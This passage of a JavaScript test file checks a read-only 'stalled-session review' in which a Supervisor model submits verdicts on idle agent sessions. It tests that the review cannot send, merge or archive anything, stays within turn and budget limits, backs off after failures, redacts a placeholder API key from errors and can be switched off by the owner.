    "acme/app#9": read("acme/app#9", "fix/header", ago(DAY)),
    "acme/app#10": read("acme/app#10", "fix/login", ago(4 * DAY))
  };
  await f.run();
  await f.run();
  const shown = (id) => f.rowOf(id).stallReview;
  assert.equal(f.reviewOf("merged").confirmed, true);
  assert.equal(f.reviewOf("merged").record.ref, "acme/app#7");
  assert.match(shown("merged").onRecord, /^Pull request acme\/app#7, opened from this session's own branch, was merged on 2026-12-16/);
  assert.equal(shown("says-merged").inWords, "Finished (not confirmed)");
  assert.equal(f.reviewOf("names-a-merged-one").confirmed, false);
  assert.equal(shown("names-a-merged-one").inWords, "Finished (not confirmed)");
  assert.equal(shown("names-a-merged-one").onRecord, undefined);
  assert.match(shown("names-a-merged-one").notConfirmed, /acme\/app#9 is merged, but no record shows this session opened it/);
  assert.equal(f.reviewOf("asked-again").confirmed, false);
  assert.match(shown("asked-again").notConfirmed, /a message asking for work arrived in the session after that/);
  assert.equal(f.reviewOf("original").record.kind, "continuation");
  assert.equal(shown("continuation").confirmed, undefined);
  // The turn was given the link it may repeat, whether the pull request was
  // opened from the session's branch, and the continuation as a related
  // session, by handle.
  const blocks = Object.fromEntries(f.calls.flatMap((call) => call.candidates).map((candidate) => [candidate.handle, candidate.bundle]));
  assert.deepEqual(blocks[f.handleOf("merged")].links, [{ label: "acme/app#7", url: "https://github.com/acme/app/pull/7" }]);
  assert.equal(blocks[f.handleOf("merged")].pullRequest.openedFromThisSessionsBranch, true);
  assert.equal(blocks[f.handleOf("names-a-merged-one")].pullRequest.openedFromThisSessionsBranch, false);
  assert.ok(blocks[f.handleOf("original")].relatedSessions.sessions.some((session) => session.handle === f.handleOf("continuation") && /a continuation the Supervisor created/.test(session.relation)));
  assert.deepEqual(f.calls.flatMap((call) => call.candidates).find((candidate) => candidate.handle === f.handleOf("original")).expect.continuedBy.map((session) => session.handle), [f.handleOf("continuation")]);
});

test("what the Supervisor stores of a pull request read keeps who opened it and its base branch, so the evidence has both after a restart", async (t) => {
  const f = stalledFleet(t, [stalled("a", { row: { branch: "fix/signup", pr: { ref: "acme/app#7", state: "OPEN" } } })]);
  f.sup.lastPrReads.set("acme/app#7", { ref: "acme/app#7", number: 7, state: "OPEN", headRef: "fix/signup", headOid: "c".repeat(40), baseRef: "release", author: "owner-account", authoredByViewer: true, ci: { state: "SUCCESS" } });
  f.sup.prReadAt.set("acme/app#7", NOW - HOUR);
  f.sup.persistLastPrReads();
  await f.run();
  // The run saved the state: what a restart reads back holds the three.
  const kept = new FleetStore({ dir: f.sup.store.dir }).lastPrReadsState()["acme/app#7"];
  assert.deepEqual([kept.baseRef, kept.author, kept.authoredByViewer, kept.readAt], ["release", "owner-account", true, ago(HOUR)]);
  const pr = f.calls[0].candidates[0].bundle.pullRequest;
  assert.deepEqual([pr.baseBranch, pr.author, pr.openedFromTheAccountTheSupervisorUses, pr.readAt], ["release", "owner-account", true, ago(HOUR)]);
  assert.match(pr.authorNote, /does not count an approving review from a pull request's own author/);
});

// ---------- the turn, its tool and its limits ----------

test("the turn is told what it is, handed the owner's instruction and one evidence block per session, and its submit tool is refused outside an open run and from any other turn", async (t) => {
  let during = null;
  const f = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 })], {
    deps: {
      stallReviewTurn: async (turn) => {
        f.calls.push(turn);
        const reviewer = f.sup.stallReviewer;
        during = {
          // Another turn, while this review is open: the owner's chat, the
          // check-in's review, a turn with no origin.
          ownerChat: assert.throws(() => reviewer.submit([cannotTellRow(turn.candidates[0].handle)], { origin: "chat", sessionId: "devices:supervisor:main" }), /only for the scheduled Supervisor stalled-session review/),
          checkin: assert.throws(() => reviewer.submit([], { origin: "supervisor-checkin", sessionId: "fleet:supervisor-checkin" }), /only for the scheduled/),
          wrongSession: assert.throws(() => reviewer.submit([], { origin: STALL_REVIEW_ORIGIN, sessionId: "devices:supervisor:main" }), /only for the scheduled/),
          bare: assert.throws(() => reviewer.submit([]), /only for the scheduled/)
        };
        return turn.submit(turn.candidates.map((candidate) => cannotTellRow(candidate.handle)));
      }
    }
  });
  // Before any run there is nothing to submit to.
  assert.throws(() => f.sup.stallReviewer.submit([], { origin: STALL_REVIEW_ORIGIN, sessionId: STALL_REVIEW_SESSION_ID }), /no review is waiting for an answer/);
  const summary = await f.run({ id: "supervisor-stall-review", name: "Supervisor stalled-session review", input: { prompt: "Tell me only what needs me." } });
  assert.equal(summary.reviewed, 2);
  assert.ok(during, "the refusals were tried while the run was open");
  // And after it, nothing again: a late answer from an abandoned turn lands nowhere.
  assert.throws(() => f.sup.stallReviewer.submit([cannotTellRow(f.handleOf("a"))], { origin: STALL_REVIEW_ORIGIN, sessionId: STALL_REVIEW_SESSION_ID }), /no review is waiting for an answer/);

  const { text, instruction, candidates } = f.calls[0];
  assert.equal(instruction, "Tell me only what needs me.");
  assert.match(text, /^\[Scheduled run "Supervisor stalled-session review"\. Now: .* 2026-12-17T05:40:00\.000Z UTC\. 2 sessions to review: S-[0-9a-f]{8}, S-[0-9a-f]{8}\.\]/);
  assert.ok(text.includes(STALL_REVIEW_PREAMBLE));
  assert.match(text, /<owner_instruction>\nTell me only what needs me\.\n<\/owner_instruction>/);
  for (const candidate of candidates) assert.ok(text.includes(`<evidence handle="${candidate.handle}">`));
  // The session's own key is not in the text: a block names it by handle.
  assert.ok(!text.includes(paseoKey("a")) && !text.includes("srv_test"));
  // The fixed part describes every field of the row and every check.
  for (const word of [...STALL_VERDICTS, "title", "asked", "stands", "whyNotMoving", "need", "nextStep", "until", "replacedBy", "reason", "missing", "never a record"]) assert.ok(STALL_REVIEW_PREAMBLE.includes(word), word);
  // With no stored instruction the default stands, the owner's to edit.
  assert.match(DEFAULT_STALL_REVIEW_PROMPT, /^You are the Supervisor, reviewing sessions that have stopped moving\./);
  assert.match(DEFAULT_STALL_REVIEW_PROMPT, /8\. When the evidence does not settle it, say cannot tell and say what is missing\./);

  // The tool: no side effect, one row per handle, at most four.
  const tool = stallSubmitTool(() => ({}));
  assert.equal(tool.name, STALL_SUBMIT_TOOL);
  assert.equal(tool.sideEffects, false);
  assert.equal(tool.parameters.properties.rows.maxItems, 4);
  assert.deepEqual(tool.parameters.properties.rows.items.properties.verdict.enum, [...STALL_VERDICTS]);
  // The turn may call the check-in's reads, not the raw chat read, and its
  // own submit tool; nothing that sends, answers, merges or schedules.
  assert.deepEqual(STALL_TOOL_ALLOWLIST.filter((name) => name !== STALL_SUBMIT_TOOL).every((name) => CHECKIN_TOOL_ALLOWLIST.includes(name)), true);
  assert.equal(STALL_TOOL_ALLOWLIST.includes("fleet_read_chat"), false);
  assert.equal(STALL_TOOL_ALLOWLIST.includes("fleet_submit_checkin"), false);
  for (const name of ["fleet_send_message", "fleet_answer_question", "fleet_act_card", "fleet_archive_session", "fleet_preferences", "schedule_message", "update_cron_job"]) assert.equal(STALL_TOOL_ALLOWLIST.includes(name), false, name);
});

test("the links code adds to a block count toward the block's bound of characters", async (t) => {
  const refs = Array.from({ length: 14 }, (_, index) => `acme/app#${index + 20}`);
  const asked = NOW - 3 * DAY;
  const long = (index) => `Step ${index} of the work is described here in plain words. `.repeat(70);
  const session = stalled("big", { row: { branch: "fix/signup", pr: { ref: "acme/app#7", state: "OPEN" } } });
  session.agent.messages = [
    typed(asked, `Fix the signup form. ${long(0)}`),
    ...Array.from({ length: 12 }, (_, index) => agent(iso(asked + (index + 1) * MIN), long(index + 1))),
    // A last report longer than a whole block: it is what gives way last,
    // by exactly as much as the block is over.
    agent(iso(asked + HOUR), `${long(99).repeat(8)}It touches ${refs.join(", ")}. Blocked on: the owner's choice of copy.`)
  ];
  const f = stalledFleet(t, [session]);
  f.sup.store.state.lastPrReads = Object.fromEntries(["acme/app#7", ...refs].map((ref) => [ref, { ref, state: "OPEN", readAt: ago(HOUR) }]));
  await f.run();
  const [{ bundle: block }] = f.calls[0].candidates;
  assert.equal(block.links.length, 9, "its own pull request and the eight named ones a block lists");
  const size = JSON.stringify(block).length;
  assert.ok(size <= STALL_BUNDLE_CHARS, `the block is ${size} characters`);
  assert.ok(size > STALL_BUNDLE_CHARS - 2_000, "and the bound is what made it this short");
});

test("a row with a problem comes back once to be fixed; what was accepted on the first attempt stands, and a third call is refused", async (t) => {
  const attempts = [];
  const f = stalledFleet(t, [stalled("a", { daysAgo: 4 }), stalled("b")], {
    deps: {
      stallReviewTurn: async (turn) => {
        const [a, b] = turn.candidates.map((candidate) => candidate.handle);
        attempts.push(turn.submit([cannotTellRow(a), { ...cannotTellRow(b), verdict: "needs_owner" }]));
        attempts.push(turn.submit([{ ...cannotTellRow(a), stands: "**Broken** now." }, { ...cannotTellRow(b), verdict: "needs_owner", need: "The owner has to choose the copy: the agent asked \"Short or long?\"" }]));
        assert.throws(() => turn.submit([cannotTellRow(a)]), /already used its attempts/);
      }
    }
  });
  const summary = await f.run();
  assert.equal(attempts[0].accepted, false);
  assert.match(attempts[0].note, /Fix these rows and call fleet_submit_stall_review once more with every row\./);
  assert.equal(attempts[1].accepted, false);
  assert.match(attempts[1].note, /No attempts left\. Rows with problems are not stored\./);
  assert.equal(summary.reviewed, 2);
  // The first attempt's good row for "a" was not undone by the second's bad one.
  assert.equal(f.reviewOf("a").stands, cannotTellRow("x").stands);
  assert.equal(f.reviewOf("b").verdict, "needs_owner");
});

test("a failed review leaves the session as it was shown before, and the session waits longer after each failure", async (t) => {
  const f = stalledFleet(t, [stalled("fails"), stalled("works", { daysAgo: 4 })], { rows: (candidate) => (candidate.handle === f.handleOf("fails") ? null : {}) });
  const first = await f.run();
  assert.deepEqual({ reviewed: first.reviewed, failed: first.failed }, { reviewed: 1, failed: 1 });
  // Today's wording stays: the fixed rule's own reason, and no reading.
  assert.equal(f.rowOf("fails").stallReview, undefined);
  assert.equal(f.rowOf("fails").reason, "no PR");
  assert.equal(f.reviewOf("fails"), null);
  const failure = f.sup.store.stallReviewFailure(paseoKey("fails"));
  assert.equal(failure.count, 1);
  assert.match(failure.reason, /No row for this handle/);

  // Inside the back-off no model is asked for it.
  f.clock.now += reviewRetryDelayMs(1) - MIN;
  const waiting = await f.run();
  assert.equal(waiting.reason, "waiting-out-failures");
  assert.equal(f.calls.length, 1);
  // After it, it is tried again; a second failure doubles the wait.
  f.clock.now += 2 * MIN;
  assert.equal((await f.run()).failed, 1);
  assert.equal(f.calls.length, 2);
  assert.equal(f.sup.store.stallReviewFailure(paseoKey("fails")).count, 2);
  f.clock.now += reviewRetryDelayMs(1) + MIN;
  assert.equal((await f.run()).reason, "waiting-out-failures");
  assert.ok(reviewRetryDelayMs(2) > reviewRetryDelayMs(1));
  f.clock.now += reviewRetryDelayMs(2);
  // A good row clears the count.
  f.sup.stallReviewer.deps.stallReviewTurn = async (turn) => turn.submit(turn.candidates.map((candidate) => cannotTellRow(candidate.handle)));
  assert.equal((await f.run()).reviewed, 1);
  assert.equal(f.sup.store.stallReviewFailure(paseoKey("fails")), null);
  assert.equal(f.rowOf("fails").stallReview.verdict, "cannot_tell");
});

test("a session whose evidence cannot be put together fails alone: the others in the turn are reviewed, and it waits out its back-off", async (t) => {
  const unreadable = paseoKey("unreadable");
  const f = stalledFleet(t, [stalled("fine"), stalled("unreadable", { daysAgo: 5 })], {
    deps: { buildStallEvidence: async (row, context) => { if (row.key === unreadable) throw new Error("the transcript went away"); return buildStallEvidence(row, context); } }
  });
  const run = await f.run();
  assert.deepEqual({ candidates: run.candidates, reviewed: run.reviewed, failed: run.failed }, { candidates: 1, reviewed: 1, failed: 1 });
  assert.deepEqual(f.calls[0].candidates.map((candidate) => candidate.handle), [f.handleOf("fine")]);
  assert.ok(f.reviewOf("fine"));
  assert.equal(f.reviewOf("unreadable"), null);
  assert.equal(f.rowOf("unreadable").stallReview, undefined, "it shows the fixed rule's label alone, as before");
  const failure = f.sup.store.stallReviewFailure(unreadable);
  assert.equal(failure.count, 1);
  assert.match(failure.reason, /^the evidence for the review could not be put together: the transcript went away/);
  // Until the back-off has passed no model is asked about it again.
  f.clock.now += MIN;
  assert.equal((await f.run()).reason, "waiting-out-failures");
  assert.equal(f.calls.length, 1);

  // When no session of a turn has evidence, no model is asked at all.
  const alone = stalledFleet(t, [stalled("unreadable")], { deps: { buildStallEvidence: async () => { throw new Error("the transcript went away"); } } });
  const none = await alone.run();
  assert.deepEqual({ reason: none.reason, failed: none.failed, reviewed: none.reviewed }, { reason: "no-evidence", failed: 1, reviewed: 0 });
  assert.equal(alone.calls.length, 0);
  assert.equal(alone.sup.store.stallReviewRuns().turns, 0, "and the run counts against no limit");
});

test("a session whose review keeps failing is given up on after four turns, shown as not read in code's own words, and tried again only when its evidence changes", async (t) => {
  // Its row never ends on a full stop, so the checks refuse it every time.
  const f = stalledFleet(t, [stalled("a")], { rows: () => ({ stands: "The work is half done and it" }) });
  const runs = [];
  for (let run = 0; run < 7; run += 1) {
    runs.push(await f.run());
    f.clock.now += 61 * MIN;
  }
  assert.equal(STALL_REVIEW_GIVE_UP_AFTER, 4);
  assert.equal(f.calls.length, 4, "seven runs an hour apart asked a model four times");
  assert.equal(f.sup.store.stallReviewRuns().turns, 4);
  assert.equal(f.sup.store.stallReviewFailure(paseoKey("a")).count, 4);
  assert.deepEqual(runs.slice(4).map((summary) => [summary.reason, summary.couldNotBeRead, summary.candidates]), Array(3).fill(["could-not-be-read", 1, 0]));

  // The row says so beside the fixed rule's own label, from the fourth
  // failure on. The words are code's: nothing a model wrote is in them.
  const lastTriedAt = iso(NOW + 3 * 61 * MIN);
  assert.deepEqual(f.rowOf("a").stallReview, {
    source: STALL_NOT_READ_NOTE,
    notRead: true,
    inWords: "Could not be read",
    line: "The review tried 4 times to read this session and failed each time; the last time, the row it wrote was refused by the checks. It will try again when the session's evidence changes.",
    lastTriedAt
  });
  assert.equal(f.rowOf("a").reason, "no PR");
  const status = fleetStatus(f.sup);
  assert.deepEqual({ total: status.notMoving.total, couldNotBeRead: status.notMoving.couldNotBeRead, sessions: status.notMoving.sessions }, { total: 0, couldNotBeRead: 1, sessions: [] });
  assert.deepEqual(status.threads.find((row) => row.key === paseoKey("a")).stallReview, "Supervisor's review: Could not be read");
  // It is not carried over a restart as a reading: the next pass finds it
  // again from the failure record, and still asks no model.
  const restarted = stalledFleet(t, [], { dir: f.dir, paseoHome: f.paseoHome, clock: f.clock });
  assert.equal(restarted.rowOf("a").stallReview, undefined);
  assert.equal((await restarted.run()).reason, "could-not-be-read");
  assert.equal(restarted.rowOf("a").stallReview.notRead, true);
  assert.equal(restarted.calls.length, 0);

  // Changed evidence is read again, and a good row replaces the notice.
  appendToTimeline(f.paseoHome, 1, [typed(f.clock.now - 30 * MIN, "Use the short copy.")]);
  f.sup.stallReviewer.deps.stallReviewTurn = async (turn) => turn.submit(turn.candidates.map((candidate) => cannotTellRow(candidate.handle)));
  assert.equal((await f.run()).reviewed, 1);
  assert.equal(f.rowOf("a").stallReview.verdict, "cannot_tell");
  assert.equal(fleetStatus(f.sup).notMoving.couldNotBeRead, undefined);
});

test("an earlier reading stays when the review gives up on the changed evidence, and says it could not be read again", async (t) => {
  const f = stalledFleet(t, [stalled("a")]);
  await f.run();
  appendToTimeline(f.paseoHome, 1, [typed(f.clock.now - 30 * MIN, "Use the short copy.")]);
  f.sup.stallReviewer.deps.stallReviewTurn = async () => { throw new Error("provider is down"); };
  for (let run = 0; run < 5; run += 1) {
    f.clock.now += 61 * MIN;
    await f.run();
  }
  const shown = f.rowOf("a").stallReview;
  assert.equal(shown.verdict, "cannot_tell");
  assert.equal(shown.changedSince, "The session's evidence has changed since this reading. The review tried 4 times to read it again and failed each time; the last time, the review's turn failed or ran out of time. It will try again when the evidence changes once more.");
  assert.equal(fleetStatus(f.sup).notMoving.total, 1, "it is still listed by the reading it has");
});

test("when a second reading fails, the first one stays, marked as older than the evidence", async (t) => {
  const f = stalledFleet(t, [stalled("a")]);
  await f.run();
  const before = f.reviewOf("a");
  appendToTimeline(f.paseoHome, 1, [typed(f.clock.now - 30 * MIN, "Use the short copy.")]);
  f.sup.stallReviewer.deps.stallReviewTurn = async (turn) => turn.submit([{ ...cannotTellRow(turn.candidates[0].handle), stands: "It is at paseo:srv_test.a now." }]);
  f.clock.now += 10 * MIN;
  const second = await f.run();
  assert.equal(second.failed, 1);
  assert.match(f.sup.store.stallReviewFailure(paseoKey("a")).reason, /the review's row was refused: Internal ids must not be shown/);
  const after = f.reviewOf("a");
  assert.equal(after.stands, before.stands);
  assert.equal(after.hash, before.hash);
  assert.equal(after.reviewedAt, before.reviewedAt);
  assert.ok(after.changedAt);
});

test("a turn that throws or runs out of time is a failure for each of its sessions, and the next run is let through", async (t) => {
  const down = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 })], { deps: { stallReviewTurn: async () => { throw new Error("provider is down: key sk-live-abcdefghijklmnopqrstuvwxyz0123456789 rejected"); } } });
  const summary = await down.run();
  assert.deepEqual({ reviewed: summary.reviewed, failed: summary.failed }, { reviewed: 0, failed: 2 });
  assert.match(summary.turnError, /provider is down/);
  assert.ok(!JSON.stringify([summary, down.sup.store.stallReviewFailure(paseoKey("a"))]).includes("abcdefghijklmnopqrstuvwxyz0123456789"));
  assert.equal(down.sup.stallReviewer.openRun, null);

  let aborted = false;
  const slow = stalledFleet(t, [stalled("a")], {
    deps: {
      stallReviewTurnTimeoutMs: 20,
      stallReviewTurn: ({ signal }) => new Promise((resolve) => { signal.addEventListener("abort", () => { aborted = true; }); setTimeout(resolve, 200); })
    }
  });
  const timedOut = await slow.run();
  assert.equal(timedOut.failed, 1);
  assert.match(timedOut.turnError, /The stalled-session review timed out\./);
  assert.equal(aborted, true);
});

test("a turn abandoned at the time limit and still alive cannot hand its rows to a later run, or use up that run's attempts", async (t) => {
  const f = stalledFleet(t, [stalled("a")], { deps: { stallReviewTurnTimeoutMs: 20 } });
  // The first turn outlives its time limit, and keeps what it was handed.
  let abandoned = null;
  f.sup.stallReviewer.deps.stallReviewTurn = (turn) => { abandoned = turn; return new Promise((resolve) => { setTimeout(resolve, 200); }); };
  const first = await f.run();
  assert.equal(first.failed, 1);
  assert.match(first.turnError, /timed out/);
  const stale = () => abandoned.submit([{ ...cannotTellRow(abandoned.candidates[0].handle), title: "From the abandoned turn" }]);
  assert.throws(stale, /no review is waiting/);

  // Six minutes later a second run is open on the same session, with the
  // same handle, and the first turn submits while it is.
  f.clock.now += 6 * MIN;
  let late = null;
  const answers = [];
  f.sup.stallReviewer.deps.stallReviewTurn = async (turn) => {
    assert.equal(turn.candidates[0].handle, abandoned.candidates[0].handle);
    try { late = stale(); } catch (error) { late = error; }
    // The open run still has both of its attempts.
    answers.push(turn.submit([{ ...cannotTellRow(turn.candidates[0].handle), stands: "No full stop" }]));
    answers.push(turn.submit([cannotTellRow(turn.candidates[0].handle)]));
  };
  const second = await f.run();
  assert.ok(late instanceof Error, "the abandoned turn's submit is refused");
  assert.match(late.message, /fleet_submit_stall_review was called by a turn that the open review did not start/);
  assert.deepEqual(answers.map((answer) => answer.accepted), [false, true]);
  assert.equal(second.reviewed, 1);
  assert.equal(f.reviewOf("a").title, "Signup form fix");
});

test("one run at a time: a second run that arrives while a review is out reviews nothing, and a run that never comes back stops counting", async (t) => {
  let release = null;
  const held = new Promise((resolve) => { release = resolve; });
  const f = stalledFleet(t, [stalled("a")], {
    deps: { stallReviewTurn: async (turn) => { await held; return turn.submit([cannotTellRow(turn.candidates[0].handle)]); } }
  });
  // From the schedule's own tick the turn is not awaited: it is reported as started.
  const started = await f.sup.runScheduledStallReview({ detach: true });
  assert.deepEqual({ deferred: started.deferred, reason: started.reason, candidates: started.candidates }, { deferred: true, reason: "review-started", candidates: 1 });
  const second = await f.run();
  assert.deepEqual({ deferred: second.deferred, reason: second.reason }, { deferred: true, reason: "review-in-progress" });
  release();
  await f.sup.stallReviewer.inFlight;
  assert.equal(f.reviewOf("a").verdict, "cannot_tell");
  assert.equal(f.sup.stallReviewHistory().length, 1);
  assert.equal(f.sup.stallReviewHistory()[0].reviewed, 1);

  // With nothing to read, the tick is answered at once with the reason.
  assert.equal((await f.sup.runScheduledStallReview({ detach: true })).reason, "nothing-to-review");

  const stuck = stalledFleet(t, [stalled("a")], { deps: { stallReviewRunStaleMs: 1, stallReviewTurn: () => new Promise(() => {}) } });
  await stuck.sup.runScheduledStallReview({ detach: true });
  await new Promise((resolve) => setTimeout(resolve, 5));
  stuck.sup.stallReviewer.deps.stallReviewTurn = async (turn) => turn.submit([cannotTellRow(turn.candidates[0].handle)]);
  // The stuck run stops counting as one, so the next is let through.
  const next = await stuck.run();
  assert.equal(next.reviewed, 1);
});

test("the daily limit on turns and the model budget pause both stop a run before any model is asked", async (t) => {
  const sessions = () => ["a", "b", "c", "d", "e", "g"].map((id, index) => stalled(id, { daysAgo: 2 + index }));
  const capped = stalledFleet(t, sessions(), { deps: { stallReviewDailyTurns: 1 } });
  assert.equal((await capped.run()).reviewed, 4);
  capped.clock.now += 10 * MIN;
  const over = await capped.run();
  assert.deepEqual({ deferred: over.deferred, reason: over.reason, waiting: over.waiting, turnsToday: over.turnsToday }, { deferred: true, reason: "daily-limit", waiting: 2, turnsToday: 1 });
  assert.equal(capped.calls.length, 1);
  // The count is per day and survives a restart.
  assert.deepEqual(new FleetStore({ dir: capped.sup.store.dir }).stallReviewRuns().turns, 1);
  capped.clock.now += DAY;
  assert.equal((await capped.run()).reviewed, 2);
  assert.equal(capped.sup.store.stallReviewRuns().turns, 1);

  const metered = [];
  const paused = stalledFleet(t, sessions(), { deps: { modelBudget: () => ({ exceeded: true, spentUsd: 5, dailyUsdLimit: 5 }) } });
  paused.sup.usage.model = (stage, record) => metered.push([stage, record]);
  const held = await paused.run();
  assert.deepEqual({ deferred: held.deferred, reason: held.reason }, { deferred: true, reason: "model-budget" });
  assert.equal(paused.calls.length, 0);
  assert.deepEqual(metered, [["stall-review", { skipped: "budget" }]]);
  assert.equal(paused.sup.store.stallReviewRuns().turns, 0);

  // A turn that runs is metered once, with how many sessions it covered.
  const counted = stalledFleet(t, sessions());
  const usage = [];
  counted.sup.usage.model = (stage, record) => usage.push([stage, record]);
  await counted.run();
  assert.deepEqual(usage, [["stall-review", { calls: 1, items: 4, ok: true, model: null }]]);
});

// ---------- nothing is acted on ----------

test("with no setting a day's backlog gets eight turns, not the whole allowance at once; the operator's variable sets another number", async (t) => {
  const backlog = () => Array.from({ length: 36 }, (_, index) => stalled(`s${index}`, { daysAgo: 2 + index / 10 }));
  const f = stalledFleet(t, backlog());
  const day = [];
  for (let run = 0; run < 9; run += 1) {
    day.push(await f.run());
    f.clock.now += 10 * MIN;
  }
  assert.equal(STALL_REVIEW_DAILY_TURNS, 8);
  assert.deepEqual(day.slice(0, 8).map((summary) => summary.reviewed), Array(8).fill(4));
  assert.deepEqual({ deferred: day[8].deferred, reason: day[8].reason, turnsToday: day[8].turnsToday, dailyTurns: day[8].dailyTurns, waiting: day[8].waiting }, { deferred: true, reason: "daily-limit", turnsToday: 8, dailyTurns: 8, waiting: 4 });
  assert.equal(f.calls.length, 8, "the ninth run asked no model");

  const raised = stalledFleet(t, backlog(), { deps: { env: { OPENAGI_SUPERVISOR_STALL_REVIEW_DAILY_TURNS: "9" } } });
  for (let run = 0; run < 9; run += 1) {
    await raised.run();
    raised.clock.now += 10 * MIN;
  }
  assert.equal(raised.calls.length, 9);
});

test("a full run sends nothing to any agent, creates no card, archives nothing and posts nothing to any chat, whatever the verdicts", async (t) => {
  const verdicts = {
    a: { verdict: "needs_owner", need: "The owner has to choose the copy: the agent asked \"Short or long?\"" },
    b: { verdict: "can_continue", nextStep: "The agent would rerun the failing test and push the fix." },
    c: { verdict: "finished" },
    d: { verdict: "replaced" },
    e: { verdict: "needs_someone_else", need: "A reviewer other than the author has to approve the pull request." },
    g: { verdict: "blocked_until", until: "The usage limit resets on 19 December at 09:00 UTC" }
  };
  const f = stalledFleet(t, Object.keys(verdicts).map((id, index) => stalled(id, { daysAgo: 2 + index })), {
    rows: (candidate) => verdicts[Object.keys(verdicts).find((id) => f.handleOf(id) === candidate.handle)]
  });
  const journal = () => (fs.existsSync(f.sup.store.journalPath) ? fs.readFileSync(f.sup.store.journalPath, "utf8") : "");
  const before = { effects: f.sideEffects(), journal: journal(), ledger: JSON.stringify(f.sup.store.state.ledger), archived: JSON.stringify(f.sup.store.state.createdSessions), preferences: JSON.stringify(f.sup.store.preferences()) };
  assert.equal((await f.run()).reviewed, 4);
  assert.equal((await f.run()).reviewed, 2);
  assert.deepEqual(f.sideEffects(), before.effects);
  assert.deepEqual(f.sideEffects(), { actions: 0, cards: 0, chatPosts: 0, chatNotices: 0, pushes: 0, sends: 0, requestsToAnotherComputer: 0 });
  assert.equal(journal(), before.journal, "no action was recorded");
  assert.equal(JSON.stringify(f.sup.store.state.ledger), before.ledger, "no nudge was counted");
  assert.equal(JSON.stringify(f.sup.store.state.createdSessions), before.archived);
  assert.equal(JSON.stringify(f.sup.store.preferences()), before.preferences);
  // The next step of a session that can continue is stored and shown, and
  // said to be unsent.
  const canContinue = f.rowOf("b").stallReview;
  assert.equal(canContinue.nextStep, verdicts.b.nextStep);
  assert.equal(canContinue.nextStepNote, "Stored for the owner. Nothing was sent to the agent.");
  // The rows keep the state and the reason the fixed rules gave them.
  for (const id of Object.keys(verdicts)) {
    assert.equal(f.rowOf(id).state, "idle-no-pr", id);
    assert.equal(f.rowOf(id).reason, "no PR", id);
  }
});

test("a computer paired worker-only reviews its own sessions and posts nothing; a session another computer hosts is not reviewed here", async (t) => {
  const f = stalledFleet(t, [stalled("mine"), stalled("hosted-elsewhere", { daysAgo: 4 }), stalled("marked-remote", { daysAgo: 5 })]);
  writeNodeConfig({ remote: "http://100.64.0.9:43210", token: null, nodeToken: "n", nodeEnrollmentConfirmed: true }, f.dir);
  // The check-in on this computer falls back to the fixed form; the review does not.
  assert.equal(f.sup.checkinComposerInForce().reason, "worker-only-node");
  // The same chat as another computer's Paseo server lists it, and one this
  // process saw marked as not local.
  const snapshot = f.sup.store.snapshot;
  f.sup.store.recordSnapshot({ ...snapshot, threads: snapshot.threads.map((row) => (row.key === paseoKey("hosted-elsewhere") ? { ...row, key: "paseo:srv_other.hosted-elsewhere" } : row)) });
  f.sup.lastThreads.set(paseoKey("marked-remote"), { key: paseoKey("marked-remote"), kind: "paseo", meta: { isLocalHost: false } });
  const before = f.sideEffects();
  const summary = await f.run();
  assert.deepEqual({ listed: summary.listed, reviewed: summary.reviewed }, { listed: 1, reviewed: 1 });
  assert.deepEqual(f.calls[0].candidates.map((candidate) => candidate.handle), [f.handleOf("mine")]);
  assert.equal(f.rowOf("mine").stallReview.verdict, "cannot_tell");
  assert.deepEqual(Object.keys(f.sup.store.stallReviews()), [paseoKey("mine")]);
  assert.deepEqual(f.sideEffects(), before);
  assert.equal(f.sideEffects().requestsToAnotherComputer, 0);
  assert.equal(f.sideEffects().chatPosts, 0);
});

// ---------- switching it off ----------

test("the owner's setting and the operator's variable each switch the review off: no run, no model, no reading shown", async (t) => {
  assert.equal(defaultPreferences().stallReview, "agent");
  assert.equal(normalizePreferences({ stallReview: "sometimes" }).stallReview, "agent");
  assert.equal(applyPreferencePatch(defaultPreferences(), { stallReview: "off" }).stallReview, "off");
  assert.deepEqual(stallReviewInForce({ stallReview: "agent" }, { env: {} }), { mode: "agent", reason: "owner-setting" });
  assert.deepEqual(stallReviewInForce({ stallReview: "off" }, { env: {} }), { mode: "off", reason: "owner-setting" });
  for (const value of ["off", "0", "false", "no", " OFF "]) assert.deepEqual(stallReviewInForce({ stallReview: "agent" }, { env: { OPENAGI_SUPERVISOR_STALL_REVIEW: value } }), { mode: "off", reason: "environment" }, value);
  // The variable cannot switch on what the owner switched off.
  assert.equal(stallReviewInForce({ stallReview: "off" }, { env: { OPENAGI_SUPERVISOR_STALL_REVIEW: "agent" } }).mode, "off");

  const env = {};
  const f = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 })], { deps: { env } });
  await f.run();
  assert.equal(f.rowOf("a").stallReview.verdict, "cannot_tell");
  assert.deepEqual(f.sup.getState().stallReview.mode, "agent");

  env.OPENAGI_SUPERVISOR_STALL_REVIEW = "off";
  appendToTimeline(f.paseoHome, 1, [typed(f.clock.now - 30 * MIN, "Use the short copy.")]);
  assert.deepEqual(await f.run(), { skipped: true, reason: "stall-review-off", offBy: "environment" });
  assert.equal(f.calls.length, 1);
  assert.equal(f.rowOf("a").stallReview, undefined, "no reading is shown while it is off");
  assert.deepEqual(f.sup.getState().stallReview, { mode: "off", reason: "environment", lastRun: f.sup.getState().stallReview.lastRun });
  assert.equal(fleetStatus(f.sup).notMoving, undefined);

  delete env.OPENAGI_SUPERVISOR_STALL_REVIEW;
  f.sup.updatePreferences({ stallReview: "off" }, { by: "owner" });
  assert.deepEqual(await f.run(), { skipped: true, reason: "stall-review-off", offBy: "owner-setting" });
  assert.equal(f.calls.length, 1);
  f.sup.updatePreferences({ stallReview: "agent" }, { by: "owner" });
  assert.equal((await f.run()).reviewed, 1, "back on, the changed session is read");
});

// ---------- what is kept ----------

test("switching the review off while a turn is out stops that turn and stores none of its rows, and off removes the conversation text the reader kept", async (t) => {
  const kept = (f) => { try { return fs.readdirSync(stallReadingsDir(f.dir)).length; } catch { return null; } };
  // The owner switches it off while the turn works; the turn is still
  // alive afterwards and submits.
  const seen = {};
  const f = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 })], { deps: {
    stallReviewTurn: async (turn) => {
      seen.keptDuringTheTurn = kept(f);
      turn.signal.addEventListener("abort", () => { seen.stopped = turn.signal.reason?.message; });
      f.sup.updatePreferences({ stallReview: "off" }, { by: "owner" });
